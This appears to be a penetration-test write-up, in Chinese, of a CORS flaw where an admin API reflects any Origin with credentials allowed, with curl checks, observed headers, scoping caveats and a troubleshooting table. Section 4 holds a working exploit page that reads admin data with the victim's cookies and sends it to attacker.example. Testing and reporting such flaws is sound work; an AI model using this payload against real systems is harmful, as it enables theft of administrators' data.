# 后台 /api/admin/* CORS 任意 Origin 反射 + Allow-Credentials:true

> 主机名已脱敏为 <HOST>。

## 0. 适用面与原理

后台 API（`/api/admin/*`）若同时满足：

```http
access-control-allow-origin: <请求的 Origin 原样回显>
access-control-allow-credentials: true
```

则任意外部站点都可在管理员浏览器已登录的前提下，跨域读取/写入后台数据。
关键是 **不能返回 `*`**（`*` 与 credentials 互斥，浏览器会拒绝）；必须是原样回显。

## 1. 前置

- 目标后台 `/api/admin/*` 可达
- 零账号即可观察 CORS 头；利用阶段需要管理员已登录，且会话 Cookie 未设 `SameSite=Lax/Strict`
- 本机有代理时必须 `curl --noproxy '*'`

## 2. 简单请求定性

```bash
curl -sk --noproxy '*' -D - -o /dev/null \
  -H 'Origin: https://evil.example' \
  'https://<HOST>/api/admin/status'
```

实测回显：

```http
HTTP/2 200
access-control-allow-origin: https://evil.example
access-control-allow-credentials: true
vary: Origin
```

## 3. 预检定性

```bash
curl -sk --noproxy '*' -D - -o /dev/null \
  -X OPTIONS 'https://<HOST>/api/admin/login' \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type'
```

实测：

```http
HTTP/2 204
access-control-allow-origin: https://evil.example
access-control-allow-credentials: true
access-control-allow-methods: GET,HEAD,PUT,PATCH,POST,DELETE
```

预检对任意源、任意方法放行 → 浏览器会允许带凭据的跨域请求。

## 4. 利用页（管理员访问即触发）

```html
<script>
fetch('https://<HOST>/api/admin/overview', {credentials: 'include'})
  .then(r => r.text())
  .then(t => fetch('https://attacker.example/?d=' + encodeURIComponent(t), {mode: 'no-cors'}));
</script>
```

同样可对写操作（POST/PATCH）发起跨域请求。

## 5. 边界（必须写进报告）

- 本次无管理员会话，**只证明配置缺陷**，未实测跨域窃取成功
- 成立前提：后台会话基于 Cookie，且浏览器未因 `SameSite=Lax/Strict` 阻断跨站请求
- 若鉴权走 Bearer 头而非 Cookie，跨域窃取价值显著降低
- 定级 medium；管理员会话下实测取数后再升 high

## 6. 失败排查

| 现象 | 原因 | 处理 |
|---|---|---|
| ACAO 是固定域名或 `*` | 白名单或通配配置 | `*` + credentials 浏览器拒绝，价值低 |
| 预检 403 | 只允许特定源 | 换 Origin 或放弃 |
| 200 但 body 是 HTML | 代理页/SPA fallback | `--noproxy '*'`，看 content-type |
| 未登录 401 | 正常 | 不能据此否定 CORS 缺陷 |